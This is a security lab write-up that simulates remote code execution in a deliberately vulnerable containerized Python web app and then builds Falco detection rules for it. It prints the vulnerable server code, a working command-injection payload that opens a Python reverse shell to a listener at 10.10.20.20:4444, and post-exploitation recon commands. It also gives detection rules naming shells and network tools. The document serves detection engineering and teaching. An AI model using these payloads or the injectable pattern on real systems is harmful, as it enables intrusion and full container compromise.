# SIM-02: Containerized Web Application RCE & Outbound Reverse Shell

![Incident ID](https://img.shields.io/badge/Incident-SIM--02-red?style=flat-square)
![MITRE ATT&CK](https://img.shields.io/badge/MITRE_ATT%26CK-T1190_%7C_T1059.004_%7C_T1071.001-purple?style=flat-square)
![Severity](https://img.shields.io/badge/Severity-Critical-darkred?style=flat-square)
![Status](https://img.shields.io/badge/Status-Mitigated_%26_Rule_Verified-brightgreen?style=flat-square)

> **Executive Summary:** Full kill-chain simulation of a remote network attack originating from `attacker-client` (`10.10.20.20`) against a containerized Python web application (`vuln-webapp`) on `container-soc-node` (`10.10.20.10:8080`). Exploits an OS Command Injection vulnerability to establish an outbound reverse shell, captures syscall-level eBPF telemetry (`dup2` socket redirection, outbound `connect`, and `execve` process lineage), and validates custom `CRITICAL` / `WARNING` Falco rules.

---

## 1. Attack Chain & Kernel Execution Mechanics

When a containerized web service passes unsanitized user input to a system shell (`subprocess.getoutput()`), an attacker on the network can break out of the intended command context and execute arbitrary binaries inside the container namespace. By opening an outbound TCP socket back to an attacker-controlled listener and duplicating file descriptors `0`, `1`, and `2` (`stdin`, `stdout`, `stderr`) onto that socket via `os.dup2()`, the attacker achieves interactive command execution without needing an inbound port or TTY allocation.

```text
[ Attacker Node: attacker-client (10.10.20.20) ]
       │
       ├── 1. Listener started: nc -lvnp 4444
       │
       ├── 2. HTTP GET /?host=127.0.0.1; python3 -c '...' ──▶ [ Target: 10.10.20.10:8080 ]
       │                                                            │
       │                                                    [ Container: vuln-webapp ]
       │                                                    │ (ID: baa5c0b0a6a2)
       │                                                    ├── Syscall: connect(10.10.20.20:4444)
       │                                                    ├── Syscall: dup2(sock, 0/1/2)
       │                                                    └── Syscall: execve("/bin/sh", "-i")
       │
       └── 3. Outbound Reverse Shell Established (172.17.0.2:40224 ──▶ 10.10.20.20:4444)
              └── Post-Exploitation Recon: id (root), hostname, uname -a, env, /etc/passwd
```

### 1.1 MITRE ATT&CK Mapping
| Attack Phase | MITRE ATT&CK Technique | Execution Vector | Security Impact |
| :--- | :---: | :--- | :--- |
| **Initial Access** | `T1190` (Exploit Public-Facing Application) | HTTP `GET` parameter `host` injection (`subprocess.getoutput`) | Arbitrary command execution in container context |
| **Execution** | `T1059.004` (Unix Shell) | `python3` spawning `/bin/sh -i` with `os.dup2()` socket redirection | Interactive `root` shell inside `vuln-webapp` without TTY |
| **Command & Control** | `T1071.001` (Application Layer Protocol / TCP) | Outbound TCP reverse shell to `10.10.20.20:4444` | Bypasses inbound firewall rules via egress connection |

---

## 2. Offensive Simulation Walkthrough

### 2.1 Vulnerable Web Application Deployment
A lightweight HTTP service (`vuln-webapp`, container ID `baa5c0b0a6a2`) based on `python:3.11-slim` was deployed on `container-soc-node` (`10.10.20.10:8080`), exposing an unsanitized `host` query parameter:

```bash
sudo docker run -d --name vuln-webapp -p 8080:8080 python:3.11-slim python3 -c '
from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse, subprocess

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        target = q.get("host", ["127.0.0.1"])[0]
        out = subprocess.getoutput(f"echo Checking host: {target}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(out.encode() + b"\n")

HTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
'
```

![Vulnerable Webapp Deployment](sim02-vuln-webapp-deploy.png)

### 2.2 Exploitation & Reverse Shell Execution (`attacker-client`)
On `attacker-client` (`10.10.20.20`), a Netcat listener was started on TCP port `4444` (`nc -lvnp 4444`), and a URL-encoded Python reverse shell payload was injected via `curl`:

```bash
curl -G "[http://10.10.20.10:8080/](http://10.10.20.10:8080/)" --data-urlencode 'host=127.0.0.1; python3 -c '\''import socket,subprocess,os;s=socket.socket();s.connect(("10.10.20.20",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'\'''
```

### 2.3 Post-Exploitation Enumeration
Once the reverse shell connected back from `10.10.20.10` (ephemeral port `40224`), system reconnaissance confirmed `uid=0(root)` execution inside container `baa5c0b0a6a2`:

```sh
id
hostname
uname -a
env
cat /etc/passwd | head -n 3
```

![RCE Reverse Shell Recon](sim02-rce-reverse-shell.png)

---

## 3. Blue Team Telemetry, Forensics & SOC Triage

### 3.1 Falco Default Ruleset Telemetry
Querying `/var/log/falco/events.json` revealed that Falco's default ruleset detected the file descriptor duplication (`evt_type=dup2`) onto the outbound TCP socket via the `Redirect STDOUT/STDIN to Network Connection in Container` rule:

```bash
sudo tail -n 3 /var/log/falco/events.json | jq '{time: .time, priority: .priority, rule: .rule, container: .output_fields["container.name"], output: .output, tags: .tags}'
```

![Falco Default Detection](sim02-falco-default-detection.png)

### 3.2 Raw Telemetry Evidence (Default Ruleset)
```json
{
  "time": "2026-12-04T14:30:32.814700672Z",
  "priority": "Notice",
  "rule": "Redirect STDOUT/STDIN to Network Connection in Container",
  "container": "vuln-webapp",
  "output": "14:30:32.814700672: Notice Redirect stdout/stdin to network connection | gparent=python3 ggparent=containerd-shim gggparent=systemd fd.sip=10.10.20.20 connection=172.17.0.2:40224->10.10.20.20:4444 lport=4444 rport=40224 fd_type=ipv4 fd_proto=tcp evt_type=dup2 user=root user_uid=0 user_loginuid=-1 process=python3 proc_exepath=/usr/local/bin/python3.11 parent=sh command=python3 -c import socket,subprocess,os;s=socket.socket();s.connect((\"10.10.20.20\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"]) terminal=0 container_id=baa5c0b0a6a2 container_name=vuln-webapp container_image_repository=python container_image_tag=3.11-slim",
  "tags": [
    "T1059",
    "container",
    "maturity_stable",
    "mitre_execution",
    "network",
    "process"
  ]
}
```

### 3.3 Forensic Artifact & IOC Summary
| Artifact Type | Observed Value | Forensic Context |
| :--- | :--- | :--- |
| **Compromised Container** | `vuln-webapp` (`baa5c0b0a6a2`) | Image `python:3.11-slim` running vulnerable HTTP listener on `:8080` |
| **Network Connection** | `172.17.0.2:40224 -> 10.10.20.20:4444` | Outbound TCP C2 session initiated by injected Python process |
| **Process Lineage** | `containerd-shim -> python3 -> sh -> python3` | Web server spawning shell and child reverse-shell interpreter (`terminal=0`) |
| **Triggered Syscalls** | `connect`, `dup2`, `execve` | Socket connection to `10.10.20.20:4444` followed by `stdin`/`stdout` redirection |
| **Incident Timestamp** | `2026-12-04T14:30:32.814700672Z` | Initial syscall capture timestamp in `/var/log/falco/events.json` |

### 3.4 Key SOC Findings & Severity Escalation Analysis
1. **Default Severity Under-Classification (`Notice`):** While Falco detected the `dup2` socket redirection, it classified the event as `Notice`—a low-priority informational tier often filtered out or deprioritized in high-volume SOC queues.
2. **Process Lineage Blind Spot (`T1190`):** Default rules did not explicitly flag a web runtime (`python3`, `node`, `php`, `java`) spawning an interactive or non-interactive shell (`sh`/`bash`) as a high-severity RCE indicator.
3. **Egress C2 Detection Requirement:** Explicit outbound connection monitoring for shells and scripting interpreters inside containers (`WARNING`/`CRITICAL`) provides clear correlation between RCE execution (`T1190`) and C2 channel establishment (`T1071.001`).

### 3.5 SOC Threat Hunting Playbook (`jq` Queries)
```bash
# 1. Hunt for stdout/stdin socket redirections in containers
sudo jq -c 'select(.rule == "Redirect STDOUT/STDIN to Network Connection in Container") | {time, container: .output_fields["container.name"], conn: .output_fields["fd.name"], cmd: .output_fields["proc.cmdline"]}' /var/log/falco/events.json

# 2. Hunt for web processes spawning shells (MITRE T1190 / T1059.004)
sudo jq -c 'select(.tags[]? == "T1190") | {time, priority, rule, output}' /var/log/falco/events.json
```

---

## 4. Remediation & Detection Engineering

### 4.1 Custom Falco Detection Rules (`/etc/falco/rules.d/web-rce-reverse-shell.yaml`)
To escalate web-borne RCE and outbound reverse shells to actionable SOC priorities, two custom Falco rules were deployed:

```yaml
- rule: Container Web Process Spawning Shell
  desc: Detect a web application process (Python/Node/PHP/Java) spawning an interactive or non-interactive shell inside a container
  condition: >
    container.id != host and
    evt.type = execve and
    proc.pname in (python, python3, node, php, java, ruby) and
    proc.name in (sh, bash, dash, ash, zsh)
  output: >
    Web process spawned shell inside container
    (container=%container.name id=%container.id image=%container.image.repository parent=%proc.pname proc=%proc.name cmd=%proc.cmdline)
  priority: CRITICAL
  tags: [container, web, T1190, T1059.004, mitre_execution]

- rule: Container Shell Outbound Network Connection
  desc: Detect a shell process inside a container initiating an outbound TCP/UDP connection (Reverse Shell behavior)
  condition: >
    container.id != host and
    evt.type = connect and
    proc.name in (sh, bash, dash, ash, python, python3, nc, ncat, curl, wget) and
    fd.sip != "127.0.0.1"
  output: >
    Container process initiated outbound connection
    (container=%container.name id=%container.id proc=%proc.name dest=%fd.name cmd=%proc.cmdline)
  priority: WARNING
  tags: [container, network, T1071.001, mitre_command_and_control]
```

### 4.2 Live Custom Rule Validation
After validating schema syntax (`sudo falco --validate /etc/falco/rules.d/web-rce-reverse-shell.yaml`) and restarting `falco-modern-bpf`, re-running the exploit from `attacker-client` triggered both custom alerts simultaneously (`Warning` on outbound `connect` and `Critical` on web process shell spawn):

![Custom Rule Critical and Warning Detection](sim02-custom-rule-detection.png)

```json
{
  "time": "2026-12-04T14:50:36.754484811Z",
  "priority": "Warning",
  "rule": "Container Shell Outbound Network Connection",
  "container": "vuln-webapp",
  "output": "14:50:36.754484811: Warning Container process initiated outbound connection (container=vuln-webapp id=baa5c0b0a6a2 proc=python3 dest=172.17.0.2:46326->10.10.20.20:4444 cmd=python3 -c import socket,subprocess,os;s=socket.socket();s.connect((\"10.10.20.20\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])) container_id=baa5c0b0a6a2 container_name=vuln-webapp container_image_repository=python container_image_tag=3.11-slim",
  "tags": [
    "T1071.001",
    "container",
    "mitre_command_and_control",
    "network"
  ]
}
```

### 4.3 Incident Containment & Cleanup
Following detection validation, the compromised `vuln-webapp` container was terminated and removed from `container-soc-node`:

```bash
sudo docker rm -f vuln-webapp
```

![Incident Containment Cleanup](sim02-cleanup.png)

### 4.4 Architectural Hardening Controls
* **Eliminate Shell Invocation in Application Code:** Replace `subprocess.getoutput()` / `shell=True` with parameterized argument lists (`subprocess.run(["ping", "-c", "1", validated_ip], shell=False)`) and strict input validation.
* **Enforce Non-Root Container Execution:** Run web workloads under an unprivileged UID (`USER 10001:10001` in `Dockerfile` or `--user 10001:10001`) to prevent immediate `root` compromise upon RCE.
* **Egress Network Segmentation:** Apply Docker network policies / host `iptables` egress rules blocking outbound connections from web-tier containers to arbitrary internal or external IPs.
* **Distroless / Minimal Base Images:** Strip interactive shells (`/bin/sh`, `/bin/bash`) and network utilities from production container images so RCE payloads cannot spawn a shell binary.
